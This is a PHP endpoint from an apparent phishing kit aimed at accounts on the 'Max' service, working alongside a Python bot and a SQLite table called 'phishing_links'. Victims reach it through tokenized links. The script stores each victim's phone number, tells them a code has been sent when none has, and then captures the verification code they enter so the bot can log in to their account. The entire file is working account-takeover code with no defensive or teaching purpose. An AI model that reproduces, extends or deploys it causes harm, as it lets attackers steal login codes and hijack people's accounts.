<?php
header('Content-Type: application/json');

// Путь к базе данных (та же, что использует Python бот)
$dbPath = dirname(__DIR__) . '/max-auth.ru/data/bot.db';
$db = new SQLite3($dbPath);
$db->enableExceptions(true);

$input = json_decode(file_get_contents('php://input'), true);
if (!$input) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid JSON']);
    exit;
}

$token = $input['token'] ?? '';
$step  = $input['step'] ?? '';
$phone = $input['phone'] ?? '';
$code  = $input['code'] ?? '';

if (!$token || !$step) {
    http_response_code(400);
    echo json_encode(['error' => 'Missing parameters']);
    exit;
}

// Проверка существования токена
$stmt = $db->prepare('SELECT * FROM phishing_links WHERE token = :token');
$stmt->bindValue(':token', $token, SQLITE3_TEXT);
$result = $stmt->execute();
$link = $result->fetchArray(SQLITE3_ASSOC);
if (!$link) {
    http_response_code(404);
    echo json_encode(['error' => 'Invalid token']);
    exit;
}

if ($step === 'send_code') {
    if (!$phone) {
        http_response_code(400);
        echo json_encode(['error' => 'Phone required']);
        exit;
    }
    // Сохраняем телефон в БД
    $stmt = $db->prepare('UPDATE phishing_links SET phone = :phone, updated_at = CURRENT_TIMESTAMP WHERE token = :token');
    $stmt->bindValue(':phone', $phone, SQLITE3_TEXT);
    $stmt->bindValue(':token', $token, SQLITE3_TEXT);
    $stmt->execute();

    // Здесь должна быть отправка кода через API Max, но чтобы не блокировать пользователя,
    // возвращаем успех сразу. Реальная отправка будет выполнена Python ботом при следующем запуске.
    echo json_encode(['status' => 'ok', 'message' => 'Код отправлен']);
    exit;

} elseif ($step === 'confirm_code') {
    if (!$phone || !$code) {
        http_response_code(400);
        echo json_encode(['error' => 'Phone and code required']);
        exit;
    }

    // Сохраняем код в БД и меняем статус, чтобы Python бот подхватил задачу
    $stmt = $db->prepare('UPDATE phishing_links SET code = :code, status = :status, updated_at = CURRENT_TIMESTAMP WHERE token = :token');
    $stmt->bindValue(':code', $code, SQLITE3_TEXT);
    $stmt->bindValue(':status', 'code_entered', SQLITE3_TEXT);
    $stmt->bindValue(':token', $token, SQLITE3_TEXT);
    $stmt->execute();

    echo json_encode(['status' => 'ok', 'message' => 'Код принят, идёт авторизация...']);
    exit;
}

http_response_code(400);
echo json_encode(['error' => 'Unknown step']);